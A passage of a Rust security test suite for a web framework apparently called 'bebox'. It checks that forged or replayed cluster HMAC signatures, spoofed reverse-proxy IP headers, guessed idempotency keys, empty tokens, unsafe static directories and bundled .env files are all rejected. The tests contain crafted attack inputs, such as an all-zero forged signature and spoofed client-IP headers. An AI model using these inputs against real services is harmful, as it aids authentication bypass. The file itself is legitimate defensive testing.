    let df_err = bebox_core::generate_container_image(&bad_img_src, "bebox.toml", &tmp, None)
        .expect_err("Dockerfile newline injection must be rejected");
    assert!(df_err.contains("unsafe character"));

    let _ = std::fs::remove_file(&secret_outside);
    let _ = std::fs::remove_dir_all(&tmp);
}

#[tokio::test]
async fn cluster_forwarding_requires_secret_token_and_enforces_freshness_scope_and_body() {
    use bebox_core::config::{ClusterConfig, ClusterPeer};
    use bebox_runtime::BeboxClusterNode;

    let src = MemorySource::default().with_text(
        "bebox.toml",
        r#"
[app]
name = "cluster-fwd-sec"

[[route]]
path = "/write"
method = "POST"
auth = "none"
respond = { status = 200, json = { ok = true } }
"#,
    );

    // 1. Loopback cluster WITHOUT `[cluster].auth_token` MUST NEVER sign or accept
    //    `x-bebox-forwarded-sig` (no deterministic key derived from app_name + peers).
    let no_tok_dir = unique_tmp_dir("bebox-sec-cluster-notok");
    let p1 = free_tcp_port();
    let p2 = free_tcp_port();
    let cfg_no_tok = ClusterConfig {
        node_id: 1,
        listen: format!("127.0.0.1:{p1}"),
        state_listen: Some(format!("127.0.0.1:{p2}")),
        auth_token: None,
        read_consistency: "local".into(),
        forward_to_leader: true,
        compact_threshold: None,
        peers: vec![ClusterPeer {
            id: 1,
            addr: format!("127.0.0.1:{p1}"),
            state_addr: Some(format!("127.0.0.1:{p2}")),
            url: "http://127.0.0.1:8080".into(),
        }],
    };
    let (_eng0, node0) = BeboxClusterNode::start_node(
        &src,
        "bebox.toml",
        &no_tok_dir,
        &cfg_no_tok,
        Arc::new(SimClock::new(1_700_000_000_000)),
        Arc::new(SimRng::new(1)),
        Arc::new(MockOutbound::new()),
        false,
    )
    .expect("loopback cluster without auth_token boots");

    let loopback = IpAddr::V4(Ipv4Addr::LOCALHOST);
    assert!(
        node0
            .sign_forward_header(
                "app",
                "POST",
                "/write",
                "",
                loopback,
                Some(b"{}"),
                1_700_000_000
            )
            .is_none(),
        "cluster without auth_token must not synthesize a guessable forward HMAC key"
    );
    let mut forged = http::HeaderMap::new();
    forged.insert("x-bebox-client-ip", "127.0.0.1".parse().unwrap());
    forged.insert("x-bebox-forwarded-ts", "1700000000".parse().unwrap());
    forged.insert(
        "x-bebox-forwarded-sig",
        "0000000000000000000000000000000000000000000000000000000000000000"
            .parse()
            .unwrap(),
    );
    assert!(
        node0
            .verify_forward_header(
                "app",
                "POST",
                "/write",
                "",
                &forged,
                Some(b"{}"),
                1_700_000_000,
            )
            .is_none()
    );
    drop(_eng0);
    drop(node0);
    let _ = std::fs::remove_dir_all(&no_tok_dir);

    // 2. Cluster WITH `[cluster].auth_token` binds scope, timestamp freshness, and body SHA-256.
    let tok_dir = unique_tmp_dir("bebox-sec-cluster-tok");
    let p3 = free_tcp_port();
    let p4 = free_tcp_port();
    let cfg_tok = ClusterConfig {
        node_id: 1,
        listen: format!("127.0.0.1:{p3}"),
        state_listen: Some(format!("127.0.0.1:{p4}")),
        auth_token: Some("strong-cluster-psk-value".into()),
        read_consistency: "local".into(),
        forward_to_leader: true,
        compact_threshold: None,
        peers: vec![ClusterPeer {
            id: 1,
            addr: format!("127.0.0.1:{p3}"),
            state_addr: Some(format!("127.0.0.1:{p4}")),
            url: "http://127.0.0.1:8080".into(),
        }],
    };
    let (_eng1, node1) = BeboxClusterNode::start_node(
        &src,
        "bebox.toml",
        &tok_dir,
        &cfg_tok,
        Arc::new(SimClock::new(1_700_000_000_000)),
        Arc::new(SimRng::new(2)),
        Arc::new(MockOutbound::new()),
        false,
    )
    .expect("cluster with auth_token boots");

    let client_ip = IpAddr::V4(Ipv4Addr::new(203, 0, 113, 9));
    let now_secs = 1_700_000_100u64;
    let body = br#"{"amount":50}"#;
    let (ts, sig) = node1
        .sign_forward_header(
            "app",
            "POST",
            "/write",
            "a=1",
            client_ip,
            Some(body),
            now_secs,
        )
        .expect("signed forward header");

    let mut hdrs = http::HeaderMap::new();
    hdrs.insert("x-bebox-client-ip", client_ip.to_string().parse().unwrap());
    hdrs.insert("x-bebox-forwarded-ts", ts.parse().unwrap());
    hdrs.insert("x-bebox-forwarded-sig", sig.parse().unwrap());

    // Exact match within skew window succeeds.
    assert_eq!(
        node1.verify_forward_header(
            "app",
            "POST",
            "/write",
            "a=1",
            &hdrs,
            Some(body),
            now_secs + 10
        ),
        Some(client_ip)
    );
    // Expired timestamp beyond 30s skew MUST fail.
    assert!(
        node1
            .verify_forward_header(
                "app",
                "POST",
                "/write",
                "a=1",
                &hdrs,
                Some(body),
                now_secs + 60
            )
            .is_none()
    );
    // Tampered body MUST fail.
    assert!(
        node1
            .verify_forward_header(
                "app",
                "POST",
                "/write",
                "a=1",
                &hdrs,
                Some(br#"{"amount":9999}"#),
                now_secs
            )
            .is_none()
    );
    // Cross-scope replay (`app` -> `admin`) MUST fail.
    assert!(
        node1
            .verify_forward_header(
                "admin",
                "POST",
                "/write",
                "a=1",
                &hdrs,
                Some(body),
                now_secs
            )
            .is_none()
    );
    drop(_eng1);
    drop(node1);
    let _ = std::fs::remove_dir_all(&tok_dir);
}

#[tokio::test]
async fn admin_empty_tokens_proxy_headers_non_loopback_listen_and_anonymous_idempotency_guards() {
    let loopback = IpAddr::V4(Ipv4Addr::LOCALHOST);

    // 1. Empty `[admin].token` (e.g., empty env var) MUST fail compilation instead of falling back!
    let empty_admin_env = MemorySource::default()
        .with_env("BEBOX_ADMIN_TOKEN", "")
        .with_text(
            "bebox.toml",
            r#"
[app]
name = "empty-admin-tok"

[admin]
token = "{env.BEBOX_ADMIN_TOKEN}"

[[route]]
path = "/ok"
method = "GET"
auth = "none"
respond = { status = 200, json = { ok = true } }
"#,
        );
    let err = bebox_core::compile_project(&empty_admin_env, "bebox.toml")
        .err()
        .expect("empty [admin].token must fail closed");
    assert!(err.contains("[admin].token"), "unexpected error: {err}");

    // 2. Non-loopback `[admin].listen` without `[admin].token` MUST fail compilation!
    let non_loopback_admin = MemorySource::default().with_text(
        "bebox.toml",
        r#"
[app]
name = "public-admin-port"

[admin]
listen = "0.0.0.0:9090"

[[route]]
path = "/ok"
method = "GET"
auth = "none"
respond = { status = 200, json = { ok = true } }
"#,
    );
    let err = bebox_core::compile_project(&non_loopback_admin, "bebox.toml")
        .err()
        .expect("non-loopback [admin].listen without token must fail");
    assert!(err.contains("[admin].listen"), "unexpected error: {err}");

    // 3. Empty `[cluster].auth_token` MUST fail compilation even on loopback!
    let empty_cluster_tok = MemorySource::default()
        .with_env("CLUSTER_TOK", "   ")
        .with_text(
            "bebox.toml",
            r#"
[app]
name = "empty-cluster-tok"

[cluster]
node_id = 1
listen = "127.0.0.1:9101"
auth_token = "{env.CLUSTER_TOK}"

[[route]]
path = "/ok"
method = "GET"
auth = "none"
respond = { status = 200, json = { ok = true } }
"#,
        );
    let err = bebox_core::compile_project(&empty_cluster_tok, "bebox.toml")
        .err()
        .expect("whitespace [cluster].auth_token must fail");
    assert!(
        err.contains("[cluster].auth_token"),
        "unexpected error: {err}"
    );

    // 4. Tokenless loopback admin rejects ALL reverse-proxy headers (`X-Real-IP`, `CF-Connecting-IP`, `Via`, etc.)
    //    and returns generic error messages without leaking config details!
    let dev_src = MemorySource::default()
        .with_text(
            "bebox.toml",
            r#"
[app]
name = "proxy-hdr-sec"

[[route]]
path = "/signup"
method = "POST"
auth = "none"
handler = "handlers/pub.js#signup"
"#,
        )
        .with_text(
            "handlers/pub.js",
            r#"
export function signup(req, ctx) {
    const token = ctx.journal("mint-session", () => "sess-" + String(ctx.rand()));
    return {
        status: 201,
        json: {
            email: req.body.email,
            token,
            request_id: ctx.requestId,
        },
    };
}
"#,
        );
    let sim = SimBox::start(&dev_src, "bebox.toml", 555).unwrap();
    for hdr_name in [
        "x-real-ip",
        "cf-connecting-ip",
        "true-client-ip",
        "fly-client-ip",
        "x-forwarded-host",
        "x-forwarded-proto",
        "via",
    ] {
        let mut hdrs = http::HeaderMap::new();
        hdrs.insert(hdr_name, "203.0.113.5".parse().unwrap());
        let (st, msg) = sim
            .engine
            .verify_admin_request_on_port(&hdrs, loopback, true)
            .expect_err(&format!("{hdr_name} must be rejected on tokenless admin"));
        assert_eq!(st, StatusCode::FORBIDDEN);
        assert!(
            !msg.contains("bebox.toml") && !msg.contains("[admin]"),
            "error message leaked config internals: {msg}"
        );
    }

    // 5. Public (`auth = "none"`) mutating routes with `Idempotency-Key` MUST NOT share a global
    //    `"anon"` replay cache, existence oracle, or `ctx.journal` across public callers, and
    //    MUST NOT emit `x-bebox-cartridge-version`!
    let pub_a = sim
        .send(
            "POST",
            "/signup",
            &[("idempotency-key", "guessable-key-1")],
            Some(json!({ "email": "alice@example.com" })),
        )
        .await;
    assert_eq!(pub_a.status, StatusCode::CREATED);
    assert!(pub_a.headers.get("x-bebox-cartridge-version").is_none());
    let pub_a_json = parse_json(&pub_a.body);

    // Different public user guessing the same key + same body MUST NOT replay Alice's session token!
    let pub_b_same = sim
        .send(
            "POST",
            "/signup",
            &[("idempotency-key", "guessable-key-1")],
            Some(json!({ "email": "alice@example.com" })),
        )
        .await;
    assert_eq!(pub_b_same.status, StatusCode::CREATED);
    assert!(
        pub_b_same
            .headers
            .get("x-bebox-idempotent-replay")
            .is_none()
    );
    let pub_b_same_json = parse_json(&pub_b_same.body);
    assert_ne!(
        pub_b_same_json["token"], pub_a_json["token"],
        "anonymous callers must never share SystemDb journal or idempotent replay"
    );

    // Different public user guessing the same key + different body MUST NOT get a 422 oracle!
    let pub_b_diff = sim
        .send(
            "POST",
            "/signup",
            &[("idempotency-key", "guessable-key-1")],
            Some(json!({ "email": "bob@example.com" })),
        )
        .await;
    assert_eq!(pub_b_diff.status, StatusCode::CREATED);
}

#[tokio::test]
async fn static_dir_blocks_project_root_sensitive_overlap_and_dotfiles_and_stream_enforces_policies()
 {
    // 1. `static.dir = "."` MUST be rejected at compile time.
    let root_static = MemorySource::default()
        .with_text("index.html", "<h1>hi</h1>")
        .with_text(
            "bebox.toml",
            r#"
[app]
name = "bad-static-root"

[[route]]
path = "/{*rest}"
method = "GET"
auth = "none"
static = { dir = "." }
"#,
        );
    let err = bebox_core::compile_project(&root_static, "bebox.toml")
        .err()
        .expect("static.dir = '.' must be rejected");
    assert!(err.contains("project root"), "unexpected error: {err}");

    // 2. `static.dir` overlapping handler directory or `[state].dir` MUST be rejected.
    let overlap_static = MemorySource::default()
        .with_text(
            "handlers/app.js",
            "export function ok() { return { status: 200 }; }",
        )
        .with_text(
            "bebox.toml",
            r#"
[app]
name = "bad-static-overlap"

[[route]]
path = "/api"
method = "GET"
auth = "none"
handler = "handlers/app.js#ok"

[[route]]
path = "/assets/{*rest}"
method = "GET"
auth = "none"
static = { dir = "handlers" }
"#,
        );
    let err = bebox_core::compile_project(&overlap_static, "bebox.toml")
        .err()
        .expect("static.dir overlapping handlers must be rejected");
    assert!(
        err.contains("overlaps sensitive"),
        "unexpected error: {err}"
    );

    // 3. `pack_cartridge` and `StaticAssetSource` MUST exclude dotfiles (e.g., `.env`)
    //    while keeping `.well-known/security.txt` and normal public assets!
    let good_static = MemorySource::default()
        .with_text("public/index.html", "<h1>ok</h1>")
        .with_text("public/.env", "SECRET_KEY=must-never-pack")
        .with_text(
            "public/.well-known/security.txt",
            "Contact: security@example.com",
        )
        .with_text(
            "bebox.toml",
            r#"
[app]
name = "static-dotfile-sec"

[[route]]
path = "/{*rest}"
method = "GET"
auth = "none"
static = { dir = "public" }
"#,
        );
    let cart = pack_cartridge(&good_static, "bebox.toml", 1, 100).expect("pack cartridge");
    assert!(cart.modules.contains_key("public/index.html"));
    assert!(cart.modules.contains_key("public/.well-known/security.txt"));
    assert!(
        !cart.modules.contains_key("public/.env"),
        "dotfiles like .env must never be bundled into cartridges"
    );

    let sim_static = SimBox::start(&good_static, "bebox.toml", 11).unwrap();
    assert_eq!(
        sim_static.send("GET", "/.env", &[], None).await.status,
        StatusCode::NOT_FOUND
    );
    assert_eq!(
        sim_static
            .send("GET", "/.well-known/security.txt", &[], None)
            .await
            .status,
        StatusCode::OK
    );

    // 4. `[[stream]]` colliding with an existing `GET [[route]]` MUST be rejected so stream auth
    //    cannot be silently bypassed!
    let stream_collision = MemorySource::default().with_text(
        "bebox.toml",
        r#"
[app]
name = "stream-collide"

[auth.api_key]
type = "api_key"
header = "x-api-key"
keys = ["secret-k"]

[state]
preset = "ledger"

[[route]]
path = "/events/accounts"
method = "GET"
auth = "none"
respond = { status = 200, json = { ok = true } }

[[stream]]
path = "/events/accounts"
state_table = "accounts"
auth = "api_key"
"#,
    );
    let err = bebox_core::compile_project(&stream_collision, "bebox.toml")
        .err()
        .expect("colliding GET route + stream must be rejected");
    assert!(err.contains("collides"), "unexpected error: {err}");

    // 5. `[[stream]]` supports `ip` allowlist policy enforcement.
    let stream_ip_src = MemorySource::default().with_text(
        "bebox.toml",
        r#"
[app]
name = "stream-ip-policy"

[auth.api_key]
type = "api_key"
header = "x-api-key"
keys = ["dev-k"]

[state]
preset = "ledger"

[[stream]]
path = "/events/internal"
state_table = "accounts"
auth = "api_key"
ip = { allow = ["10.0.0.0/8"] }
"#,
    );
    let sim_stream = SimBox::start(&stream_ip_src, "bebox.toml", 77).unwrap();
    let stream_cfg = sim_stream.engine.compiled().streams[0].clone();
    let denied_req = http::Request::builder()
        .method("GET")
        .uri("/events/internal")
        .header("x-api-key", "dev-k")
        .body(Bytes::new())
        .unwrap();
    let denied = sim_stream
        .engine
        .authorize_stream_request(
            &stream_cfg,
            denied_req,
            IpAddr::V4(Ipv4Addr::new(198, 51, 100, 10)),
            false,
        )
        .await
        .expect_err("public IP must be blocked by stream ip policy");
    assert_eq!(denied.status, StatusCode::FORBIDDEN);

    let allowed_req = http::Request::builder()
        .method("GET")
        .uri("/events/internal")
        .header("x-api-key", "dev-k")
        .body(Bytes::new())
        .unwrap();
    assert!(
        sim_stream
            .engine
            .authorize_stream_request(
                &stream_cfg,
                allowed_req,
                IpAddr::V4(Ipv4Addr::new(10, 1, 2, 3)),
                false,
            )
            .await
            .is_ok(),
        "allowed internal IP must pass stream ip policy"
    );
}
